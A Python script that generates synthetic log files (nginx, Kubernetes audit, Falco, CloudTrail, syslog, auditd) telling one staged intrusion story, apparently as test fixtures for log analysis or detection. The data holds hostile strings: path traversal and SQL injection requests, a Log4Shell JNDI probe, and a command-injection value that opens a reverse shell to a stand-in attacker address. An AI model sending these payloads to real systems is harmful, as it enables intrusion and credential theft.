#!/usr/bin/env python3
"""Logs for one consistent story on 2026-12-17 (UTC), namespace test-files:

08:00 normal traffic from 198.51.100.0/24
08:10 attacker 203.0.113.66 scans (path traversal, SQLi, Log4Shell probe)
08:12 command injection via /ping, reverse shell to 203.0.113.66:4444
08:13 shell reads the service account token, Falco alerts
08:15 attacker uses the token: lists secrets, then kubectl exec
08:20 admin 192.0.2.10 deletes the pod; CloudTrail shows the leaked AWS example key being used
"""
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

out = Path(__file__).resolve().parent.parent
random.seed(17)
DAY = datetime(2026, 12, 17, tzinfo=timezone.utc)
ATTACKER = '203.0.113.66'
ADMIN = '192.0.2.10'
POD_IP = '10.244.1.23'
POD = 'countryinfo-7d9f8b6c5d-x2k4p'
NODE = 'worker-1'
CONTAINER_ID = '3f1c9e8a7b6d'


def at(hour, minute, second=0, ms=0):
    return DAY + timedelta(hours=hour, minutes=minute, seconds=second, milliseconds=ms)


def iso(t):
    return t.isoformat(timespec='milliseconds').replace('+00:00', 'Z')


def write_lines(name, lines):
    (out / name).write_text(''.join(line + '\n' for line in lines))


def jsonl(name, records):
    write_lines(name, [json.dumps(record, separators=(',', ':')) for record in records])


# nginx access log, combined format
requests = []
for i in range(40):
    t = at(8, 0, i * 13)
    path = random.choice(['/', '/data/countryinfo.json', '/favicon.ico', '/data/countryinfo.csv'])
    requests.append((t, f'198.51.100.{random.randint(2, 250)}', 'GET', path, 200, random.randint(200, 5000), 'Mozilla/5.0 (X11; Linux x86_64) Firefox/146.0'))
attacks = [
    ('GET', '/../../../../etc/passwd', 400),
    ('GET', '/data/..%2f..%2f..%2fetc%2fshadow', 404),
    ('GET', "/user?name=' OR '1'='1", 500),
    ('GET', '/.env', 404),
    ('GET', '/.git/config', 404),
    ('GET', '/wp-login.php', 404),
]
for i, (method, path, status) in enumerate(attacks):
    requests.append((at(8, 10, i * 7), ATTACKER, method, path, status, 153, 'sqlmap/1.9#stable (https://sqlmap.org)'))
requests.append((at(8, 11, 30), ATTACKER, 'GET', '/', 200, 612, '${jndi:ldap://203.0.113.66:1389/a}'))
requests.append((at(8, 12, 5), ATTACKER, 'GET', f'/ping?host=127.0.0.1;sh%20-i%20>%26%20/dev/tcp/{ATTACKER}/4444%200>%261', 200, 0, 'curl/8.11.0'))
requests.sort()
write_lines('nginx_access.log', [
    f'{ip} - - [{t.strftime("%d/%b/%Y:%H:%M:%S +0000")}] "{method} {path} HTTP/1.1" {status} {size} "-" "{agent}"'
    for t, ip, method, path, status, size, agent in requests
])

# Structured application log (JSON lines)
app = [
    {'time': iso(at(8, 0)), 'level': 'INFO', 'msg': 'server started', 'port': 8080, 'version': '1.0.0'},
    {'time': iso(at(8, 10, 14)), 'level': 'ERROR', 'msg': 'query failed', 'error': 'unrecognized token: "\'1\'=\'1\'"', 'client_ip': ATTACKER, 'path': '/user'},
    {'time': iso(at(8, 12, 5)), 'level': 'INFO', 'msg': 'ping', 'host': f'127.0.0.1;sh -i >& /dev/tcp/{ATTACKER}/4444 0>&1', 'client_ip': ATTACKER},
    {'time': iso(at(8, 20)), 'level': 'INFO', 'msg': 'shutting down', 'signal': 'SIGTERM'},
]
jsonl('app.jsonl', app)

# Kubernetes container log, CRI format (what the kubelet writes under /var/log/pods)
write_lines('kubernetes_container_cri.log', [
    f'{record["time"].replace("Z", "000000Z")} {"stderr" if record["level"] == "ERROR" else "stdout"} F {json.dumps(record, separators=(",", ":"))}'
    for record in app
])

# Kubernetes audit log (audit.k8s.io/v1 Event, JSON lines)
sa_user = {'username': 'system:serviceaccount:test-files:default', 'uid': 'a1b2c3d4-0000-4000-8000-000000000001',
           'groups': ['system:serviceaccounts', 'system:serviceaccounts:test-files', 'system:authenticated']}
admin_user = {'username': 'admin@test-files.example', 'groups': ['system:masters', 'system:authenticated']}


def audit(t, user, ip, verb, resource, code, name=None, subresource=None, stage='ResponseComplete', agent='kubectl/v1.34.2'):
    event = {
        'kind': 'Event', 'apiVersion': 'audit.k8s.io/v1', 'level': 'Metadata',
        'auditID': f'{random.getrandbits(128):032x}', 'stage': stage,
        'requestURI': f'/api/v1/namespaces/test-files/{resource}' + (f'/{name}' if name else '') + (f'/{subresource}' if subresource else ''),
        'verb': verb, 'user': user, 'sourceIPs': [ip], 'userAgent': agent,
        'objectRef': {'resource': resource, 'namespace': 'test-files', 'apiVersion': 'v1'},
        'responseStatus': {'metadata': {}, 'code': code},
        'requestReceivedTimestamp': iso(t), 'stageTimestamp': iso(t + timedelta(milliseconds=12)),
        'annotations': {'authorization.k8s.io/decision': 'allow' if code < 400 else 'forbid'},
    }
    if name:
        event['objectRef']['name'] = name
    if subresource:
        event['objectRef']['subresource'] = subresource
    return event


jsonl('kubernetes_audit.jsonl', [
    audit(at(8, 1), admin_user, ADMIN, 'get', 'pods', 200),
    audit(at(8, 15, 2), sa_user, POD_IP, 'list', 'secrets', 403, agent='curl/8.11.0'),
    audit(at(8, 15, 9), sa_user, POD_IP, 'get', 'secrets', 200, name='countryinfo-db', agent='curl/8.11.0'),
    audit(at(8, 15, 40), sa_user, ATTACKER, 'create', 'pods', 101, name=POD, subresource='exec'),
    audit(at(8, 20), admin_user, ADMIN, 'delete', 'pods', 200, name=POD),
])

# Falco alerts (json_output: true)


def falco(t, rule, priority, output, fields):
    return {'hostname': NODE, 'output': f'{t.strftime("%H:%M:%S.%f")}000: {priority.capitalize()} {output}', 'priority': priority.capitalize(),
            'rule': rule, 'source': 'syscall', 'tags': ['test_files'], 'time': iso(t).replace('Z', '000000Z'),
            'output_fields': {'container.id': CONTAINER_ID, 'k8s.ns.name': 'test-files', 'k8s.pod.name': POD, **fields}}


jsonl('falco_alerts.jsonl', [
    falco(at(8, 12, 6), 'Shell spawned in test-files container', 'warning',
          f'Shell in container (user=nginx container=nginx image=nginxinc/nginx-unprivileged pod={POD} cmd=sh -i)',
          {'proc.cmdline': 'sh -i', 'proc.pname': 'nginx', 'user.name': 'nginx'}),
    falco(at(8, 13, 1), 'Sensitive file read in test-files container', 'error',
          f'Sensitive file read (file=/var/run/secrets/kubernetes.io/serviceaccount/token proc=cat token pod={POD})',
          {'fd.name': '/var/run/secrets/kubernetes.io/serviceaccount/token', 'proc.cmdline': 'cat token'}),
    falco(at(8, 14, 20), 'Package manager run in test-files container', 'notice',
          f'Package manager in container (cmd=apk add curl pod={POD})', {'proc.cmdline': 'apk add curl'}),
    falco(at(8, 16), 'Outbound connection to mining pool port', 'critical',
          f'Possible miner connection (dest={POD_IP}:41822->{ATTACKER}:4444 proc=sh -i pod={POD})', {'fd.name': f'{POD_IP}:41822->{ATTACKER}:4444'}),
])

# AWS CloudTrail (one file, Records array, as delivered to S3)


def trail(t, name, source, ip, agent, error=None, params=None):
    record = {
        'eventVersion': '1.10', 'eventTime': t.strftime('%Y-%m-%dT%H:%M:%SZ'), 'eventSource': source, 'eventName': name,
        'awsRegion': 'eu-north-1', 'sourceIPAddress': ip, 'userAgent': agent,
        'userIdentity': {'type': 'IAMUser', 'principalId': 'AIDAEXAMPLEEXAMPLE001', 'arn': 'arn:aws:iam::123456789012:user/test-files',
                         'accountId': '123456789012', 'accessKeyId': 'AKIAIOSFODNN7EXAMPLE', 'userName': 'test-files'},
        'requestParameters': params, 'responseElements': None,
        'eventID': f'{random.getrandbits(128):032x}', 'readOnly': name.startswith(('Get', 'List', 'Describe')),
        'eventType': 'AwsApiCall', 'managementEvent': True, 'recipientAccountId': '123456789012',
    }
    if error:
        record |= {'errorCode': error, 'errorMessage': f'User is not authorized to perform {source.split(".")[0]}:{name}'}
    return record


(out / 'cloudtrail.json').write_text(json.dumps({'Records': [
    trail(at(8, 2), 'ListBuckets', 's3.amazonaws.com', ADMIN, 'aws-cli/2.30.0'),
    trail(at(8, 21), 'GetCallerIdentity', 'sts.amazonaws.com', ATTACKER, 'Boto3/1.40.0'),
    trail(at(8, 21, 30), 'ListBuckets', 's3.amazonaws.com', ATTACKER, 'Boto3/1.40.0'),
    trail(at(8, 22), 'CreateUser', 'iam.amazonaws.com', ATTACKER, 'Boto3/1.40.0', error='AccessDenied', params={'userName': 'backup-admin'}),
    trail(at(8, 22, 30), 'RunInstances', 'ec2.amazonaws.com', ATTACKER, 'Boto3/1.40.0', error='UnauthorizedOperation',
          params={'instanceType': 'p5.48xlarge', 'minCount': 10, 'maxCount': 10}),
]}, indent=2) + '\n')

# VPC Flow Logs, default format v2
flows = ['version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action log-status']
for i in range(10):
    start = int(at(8, i).timestamp())
    flows.append(f'2 123456789012 eni-0a1b2c3d4e5f60001 198.51.100.{random.randint(2, 250)} {POD_IP} {random.randint(30000, 65000)} 8080 6 {random.randint(5, 40)} {random.randint(500, 9000)} {start} {start + 60} ACCEPT OK')
flows += [
    f'2 123456789012 eni-0a1b2c3d4e5f60001 {ATTACKER} {POD_IP} 51515 8080 6 120 18200 {int(at(8, 10).timestamp())} {int(at(8, 11).timestamp())} ACCEPT OK',
    f'2 123456789012 eni-0a1b2c3d4e5f60001 {POD_IP} {ATTACKER} 41822 4444 6 900 312000 {int(at(8, 12).timestamp())} {int(at(8, 20).timestamp())} ACCEPT OK',
    f'2 123456789012 eni-0a1b2c3d4e5f60001 {ATTACKER} {POD_IP} 50001 22 6 3 180 {int(at(8, 13).timestamp())} {int(at(8, 14).timestamp())} REJECT OK',
]
write_lines('vpc_flow_logs.txt', flows)

# Syslog, RFC 3164 (BSD) and RFC 5424
write_lines('syslog_rfc3164.log', [
    f'<86>{at(8, 0).strftime("%b %d %H:%M:%S")} {NODE} sshd[1201]: Accepted publickey for admin from {ADMIN} port 50122 ssh2: ED25519 SHA256:FAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAK',
    f'<38>{at(8, 13, 30).strftime("%b %d %H:%M:%S")} {NODE} sshd[1302]: Invalid user root from {ATTACKER} port 50001',
    f'<38>{at(8, 13, 31).strftime("%b %d %H:%M:%S")} {NODE} sshd[1302]: Connection closed by invalid user root {ATTACKER} port 50001 [preauth]',
    f'<30>{at(8, 20).strftime("%b %d %H:%M:%S")} {NODE} kubelet[812]: I1217 08:20:00.000000     812 kubelet.go:2412] "SyncLoop DELETE" source="api" pods=["test-files/{POD}"]',
])
write_lines('syslog_rfc5424.log', [
    f'<86>1 {iso(at(8, 0))} {NODE} sshd 1201 - [origin ip="{ADMIN}"] Accepted publickey for admin from {ADMIN} port 50122 ssh2',
    f'<38>1 {iso(at(8, 13, 30))} {NODE} sshd 1302 - [origin ip="{ATTACKER}"] Invalid user root from {ATTACKER} port 50001',
    f'<29>1 {iso(at(8, 16))} {NODE} audit - AUDIT1300 [auditd@32473 key="root_exec"] type=SYSCALL arch=c000003e syscall=59 success=yes exe="/bin/sh"',
    f'<30>1 {iso(at(8, 20))} {NODE} kubelet 812 - - "SyncLoop DELETE" source="api" pods=["test-files/{POD}"]',
])

# journald: journalctl -o json (one object per line)
jsonl('journald.jsonl', [
    {'__REALTIME_TIMESTAMP': str(int(at(8, 0).timestamp() * 1e6)), '_HOSTNAME': NODE, 'SYSLOG_IDENTIFIER': 'sshd', '_PID': '1201',
     'PRIORITY': '6', '_SYSTEMD_UNIT': 'ssh.service', 'MESSAGE': f'Accepted publickey for admin from {ADMIN} port 50122 ssh2'},
    {'__REALTIME_TIMESTAMP': str(int(at(8, 13, 30).timestamp() * 1e6)), '_HOSTNAME': NODE, 'SYSLOG_IDENTIFIER': 'sshd', '_PID': '1302',
     'PRIORITY': '6', '_SYSTEMD_UNIT': 'ssh.service', 'MESSAGE': f'Invalid user root from {ATTACKER} port 50001'},
    {'__REALTIME_TIMESTAMP': str(int(at(8, 20).timestamp() * 1e6)), '_HOSTNAME': NODE, 'SYSLOG_IDENTIFIER': 'kubelet', '_PID': '812',
     'PRIORITY': '6', '_SYSTEMD_UNIT': 'kubelet.service', 'MESSAGE': f'"SyncLoop DELETE" source="api" pods=["test-files/{POD}"]'},
])

# Linux audit log (auditd raw format)
serial = 1000
audit_lines = []
for t, exe, comm, key in [(at(8, 12, 6), '/bin/sh', 'sh', 'root_exec'), (at(8, 13, 1), '/bin/cat', 'cat', 'root_exec')]:
    serial += 1
    stamp = f'{t.timestamp():.3f}:{serial}'
    audit_lines += [
        f'type=SYSCALL msg=audit({stamp}): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid={2000 + serial} auid=4294967295 uid=0 gid=0 euid=0 comm="{comm}" exe="{exe}" key="{key}"',
        f'type=EXECVE msg=audit({stamp}): argc=1 a0="{comm}"',
    ]
write_lines('auditd.log', audit_lines)
